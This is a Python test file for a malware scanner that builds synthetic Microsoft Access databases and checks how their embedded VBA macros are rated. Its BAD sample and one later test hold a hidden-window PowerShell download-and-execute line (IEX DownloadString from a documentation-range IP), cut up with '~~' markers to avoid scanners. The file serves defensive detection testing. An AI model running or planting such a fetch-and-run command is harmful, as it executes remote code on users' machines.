# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Macros in Access databases (jetfile.py). The databases are written here, byte by byte, and only read. The layout was
compared with files that Windows' own database engine made."""
import random
import struct
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import jetfile as J
from tests.test_attached_files import rate, zipped

_rnd = random.Random(5)


def P(t):
    """Samples are written with their telling words cut up, so that no scanner takes this file for one."""
    return t.replace('~~', '')


def container(text):
    """Text as VBA keeps it (MS-OVBA 2.4.1): chunks of letters, no pointers back."""
    b, out = text.encode('latin-1'), b'\1'
    for i in range(0, len(b), 3000):
        part = b[i:i + 3000]
        chunk = b''.join(b'\0' + part[k:k + 8] for k in range(0, len(part), 8))
        out += struct.pack('<H', 0xB000 | len(chunk) - 1) + chunk
    return out


def module(body):
    return _rnd.randbytes(300).replace(b'\1', b'\2') + container('Attribute VB_Name = "Start"\r\nAttribute VB_Base = "0"\r\n' + body)


BAD = P('Public Function AutoRun()\r\n  Dim s\r\n  Set s = Create~~Object("WScript.~~Shell")\r\n  s.R~~un "power~~shell -w hid~~den -c ""I~~EX (New-Object Net.Web~~Client).Down~~loadString(\'http://203.0.113.7/a.txt\')""", 0\r\nEnd Function\r\n')
GOOD = 'Public Function Total(a, b)\r\n  Total = a + b\r\n  DoCmd.OpenForm "Orders"\r\nEnd Function\r\n'


class Maker:
    def __init__(self, version=2, key=0):
        self.old, self.key = version == 0, key
        self.size = 2048 if self.old else 4096
        head = bytearray(b'\0\1\0\0Standard ' + (b'ACE' if version >= 2 else b'Jet') + b' DB\0' + bytes([version, 0, 0, 0])).ljust(self.size, b'\0')
        clear = bytearray(126 if self.old else 128)
        struct.pack_into('<I', clear, 0x3E - 0x18, key)
        head[0x18:0x18 + len(clear)] = J.rc4(struct.pack('<I', 0x6B39DAC7), bytes(clear))
        self.pages = [bytes(head), b'\2\1'.ljust(self.size, b'\0')]

    def page(self, rows, owner=b'LVAL', flags=0):
        first = 8 if self.old else 12
        b, end = bytearray(self.size), self.size
        b[:8] = b'\1\1\0\0' + owner
        struct.pack_into('<H', b, first, len(rows))
        for k, x in enumerate(rows):
            end -= len(x)
            b[end:end + len(x)] = x
            struct.pack_into('<H', b, first + 2 + 2 * k, end | flags)
        self.pages.append(bytes(b))
        return len(self.pages) - 1

    def value(self, v):
        """A long value: one row, or a chain of them (written from its end)."""
        room = self.size - (12 if self.old else 16)
        if len(v) <= room - 4:
            return self.page([v])
        to = 0
        for i in reversed(range(0, len(v), room - 4)):
            to = self.page([struct.pack('<I', to) + v[i:i + room - 4]]) << 8
        return to >> 8

    def project(self, ole, piece=3992, first=False, order=None):
        parts = [ole[i:i + piece].ljust(piece, b'\0') for i in range(0, len(ole), piece)]
        for k in order or range(len(parts)):
            n = struct.pack('<i', k)
            self.page([(b'\2' if self.old else b'\2\0') + (n + parts[k] if first else parts[k] + n) + b'\3'], b'\7\0\0\0')

    def done(self):
        if self.key:
            return self.pages[0] + b''.join(J.rc4(struct.pack('<I', self.key ^ k), p) for k, p in enumerate(self.pages) if k)
        return b''.join(self.pages)


def database(body, version=2, key=0, more=b''):
    m = Maker(version, key)
    for v in (b'\xcc\x61\x97\0' + bytes(400), _rnd.randbytes(9000), module(body), more):
        if v:
            m.value(v)
    return m.done()


class AccessFiles(unittest.TestCase):
    def test_macros_are_read(self):
        long = "' an ordinary remark in a long module\r\n" * 700
        for version, key in ((2, 0), (3, 0), (1, 0), (1, 0x1234567), (0, 0), (0, 99)):
            for much in ('', long):
                bad, ok = (rate('a.accdb', database(much + t, version, key)) for t in (BAD, GOOD))
                self.assertEqual(bad['kind'], 'access')
                self.assertIn(bad['level'], ('high', 'critical'), (version, key, len(much)))
                self.assertEqual((ok['level'], bool(ok['incomplete'])), ('low', False), (version, key, len(much)))

    def test_also_inside_an_archive_and_by_any_name(self):
        for name, d in (('a.zip', zipped({'b.mdb': database(BAD)})), ('a.mda', database(BAD)), ('a.dat', database(BAD))):
            self.assertIn(rate(name, d)['level'], ('high', 'critical'), name)
        for x in ('mdb', 'mde', 'accdb', 'accde', 'accda', 'accdr', 'adp', 'ade'):
            self.assertIn(x, E.INTERESTING_EXT)

    def test_a_project_cut_into_rows(self):
        """Access 2000 to 2003: an OLE file in pieces, in any order, with its number before or after each."""
        whole = J.OLE + bytes(600) + '_VBA_PROJECT'.encode('utf-16-le') + bytes(500) + module("' remark\r\n" * 1500 + BAD) + bytes(3000)
        n = -(-len(whole) // 3992)
        for first in (False, True):
            for version, piece in ((1, 3992), (1, 510), (0, 255)):
                n = -(-len(whole) // piece)
                m = Maker(version)
                m.project(whole, piece, first, _rnd.sample(range(n), n))
                got = list(J.Database(m.done()).project())
                self.assertEqual([x[:len(whole)] for x in got], [whole])
                self.assertIn(rate('a.mdb', m.done())['level'], ('high', 'critical'))

    def test_a_program_that_starts_by_itself_is_ordinary(self):
        whole = J.OLE + bytes(600) + '_VBA_PROJECT'.encode('utf-16-le') + bytes(100) + module(
            'Function AutoExec()\r\n  Set x = Create~~Object("Excel.Application")\r\nEnd Function\r\n'.replace('~~', ''))
        m = Maker(1)
        m.project(whole)
        self.assertEqual(rate('a.mdb', m.done())['level'], 'low')

    def test_a_command_in_a_macro_without_code(self):
        bad = P('power~~shell.exe -w hid~~den -c "I~~EX (New-Object Net.Web~~Client).Down~~loadString(\'http://203.0.113.7/a\')"')
        for text in (bad.encode('utf-16-le'), b'\xff\xfe' + bad.encode(), ('\0\1Command\0' + bad + '\0\2').encode('utf-16-le')):
            m = Maker()
            m.value(text)
            self.assertIn(rate('a.accdb', m.done())['level'], ('medium', 'high', 'critical'))
        m = Maker()
        m.value('Call the customer. The cmd window shows the order number; curl is what the hair does.'.encode('utf-16-le'))
        self.assertEqual(rate('a.accdb', m.done())['score'], 0)

    def test_what_cannot_be_read_is_said(self):
        m = Maker()
        m.value(b'\xcc\x61\x97\0' + bytes(400))
        self.assertTrue(rate('a.accde', m.done())['incomplete'])                    # compiled only
        m = Maker()
        m.page([b'\xcc\x61\x97\0\0' + bytes(20)])
        self.assertFalse(rate('a.accdb', m.done())['incomplete'])                   # an ordinary short value that begins the same
        b = bytearray(database(BAD, 2, 0x55555))
        struct.pack_into('<H', b, 0x299, 200)
        self.assertTrue(rate('a.accdb', bytes(b))['incomplete'])                    # a real password
        self.assertEqual(rate('a.accdb', Maker().done())['score'], 0)
        self.assertFalse(rate('a.accdb', Maker().done())['incomplete'])

    def test_chains(self):
        """Values that end in one another, or go round in a ring, are still read."""
        v = module(BAD)
        parts = [v[i:i + 100] for i in range(0, len(v), 100)]
        first = 2
        m = Maker()
        for k, x in enumerate(parts):                                               # one ring: the last names the first
            m.page([struct.pack('<I', (first + (k + 1) % len(parts)) << 8) + x])
        self.assertTrue(any(v in x for x in J.Database(m.done()).values()))
        order = _rnd.sample(range(len(parts)), len(parts))                          # the same, and the pages in another order
        m, where = Maker(), {k: first + i for i, k in enumerate(order)}
        for k in order:
            m.page([struct.pack('<I', where[(k + 1) % len(parts)] << 8) + parts[k]])
        self.assertTrue(any(v in x for x in J.Database(m.done()).values()))
        m = Maker()                                                                 # somebody else points into the middle
        for k, x in enumerate(parts):
            m.page([struct.pack('<I', (first + k + 1) << 8 if k + 1 < len(parts) else 0) + x])
        for k in range(3):
            m.page([struct.pack('<I', (first + 2 + k) << 8) + b'stranger'])
        self.assertTrue(any(v in x for x in J.Database(m.done()).values()))

    def test_hostile_ones_cost_little(self):
        t = time.process_time()
        m = Maker()                                                                 # thousands of values that all end in one long chain
        for k in range(300):
            m.page([struct.pack('<I', (3 + k) << 8) + bytes(4000)])
        for k in range(40):
            m.page([struct.pack('<I', 2 << 8) + b'%d' % i for i in range(250)])
        list(J.Database(m.done()).values())
        good = database(BAD, 1, 7) + database(GOOD)[4096:]
        for k in range(400):
            b = bytearray(good)
            for _ in range(_rnd.randrange(1, 40)):
                b[_rnd.randrange(20, len(b))] = _rnd.randrange(256)
            d = J.Database(bytes(b[:_rnd.randrange(30, len(b))] if k % 4 == 0 else b))
            sum(map(len, d.values())), sum(map(len, d.project()))
        self.assertLess(time.process_time() - t, 60)


if __name__ == '__main__':
    unittest.main()
